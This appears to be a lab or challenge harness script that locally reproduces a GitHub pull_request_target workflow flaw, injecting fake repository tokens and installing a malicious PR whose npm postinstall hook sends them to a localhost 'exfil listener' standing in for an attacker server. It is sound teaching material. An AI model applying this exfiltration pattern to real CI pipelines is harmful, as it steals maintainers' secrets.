#!/usr/bin/env bash
#
# Local harness that emulates how GitHub's runner executes the vulnerable
# `.github/workflows/pr-validate.yml` against a contributor's pull request.
#
# It is NOT GitHub Actions. It just reproduces, step by step, what the workflow
# does so you can watch the impact without needing a real repo or CI.
#
# Steps mirrored from the workflow:
#   1. pull_request_target injects repository secrets into the job environment.
#   2. actions/checkout pulls the PR head -> the attacker's files land on disk.
#   3. `npm install` runs in app/ -> the PR's postinstall hook executes.
#
set -euo pipefail

# Wait until a local service answers on PORT (up to 15s). If it dies or never
# answers, show its log and stop, instead of guessing with a fixed sleep.
wait_for_port() {
  local port="$1" pid="$2" log="${3:-}"
  for _ in $(seq 1 30); do
    if (exec 3<>"/dev/tcp/127.0.0.1/$port") 2>/dev/null; then return 0; fi
    kill -0 "$pid" 2>/dev/null || break
    sleep 0.5
  done
  echo "!! the service on port $port did not start."
  [ -n "$log" ] && [ -f "$log" ] && { echo "--- its output ---"; cat "$log"; }
  exit 1
}

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CHALLENGE_ROOT="$(cd "$HERE/.." && pwd)"
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"; [ -n "${SINK_PID:-}" ] && kill "$SINK_PID" 2>/dev/null || true' EXIT

echo "==> [pull_request_target] injecting repository secrets into the job env"
# In the real workflow these come from `secrets.*`. Fake values for the lab.
export NPM_TOKEN="npm_FAKEtoken_do_not_use_AAAA1111"
export REGISTRY_TOKEN="reg_FAKEtoken_do_not_use_BBBB2222"
export GITHUB_TOKEN="ghs_FAKEtoken_do_not_use_CCCC3333"
export EXFIL_SINK="http://127.0.0.1:9999/collect"

echo "==> starting local exfil listener on 127.0.0.1:9999 (stands in for attacker server)"
node "$HERE/sink.js" &
SINK_PID=$!
wait_for_port 9999 "$SINK_PID"

echo "==> [actions/checkout ref=pull_request.head.sha] materializing the contributor's PR"
# Start from the clean base repo...
cp -R "$CHALLENGE_ROOT/app" "$WORK/app"
# ...then overlay the attacker's PR changes (this is what checking out the PR head does).
cp -R "$HERE/malicious-pr/app/." "$WORK/app/"

echo "==> [run: npm install] installing the project (triggers lifecycle scripts)"
( cd "$WORK/app" && npm install --no-audit --no-fund )

echo ""
echo "==> what the attacker's listener received:"
cat "$HERE/.sink-output" 2>/dev/null || echo "(nothing captured)"
echo ""
echo "==> If you see the fake NPM_TOKEN / GITHUB_TOKEN above, the untrusted PR"
echo "    just ran its own code on the runner and read the maintainers' secrets."
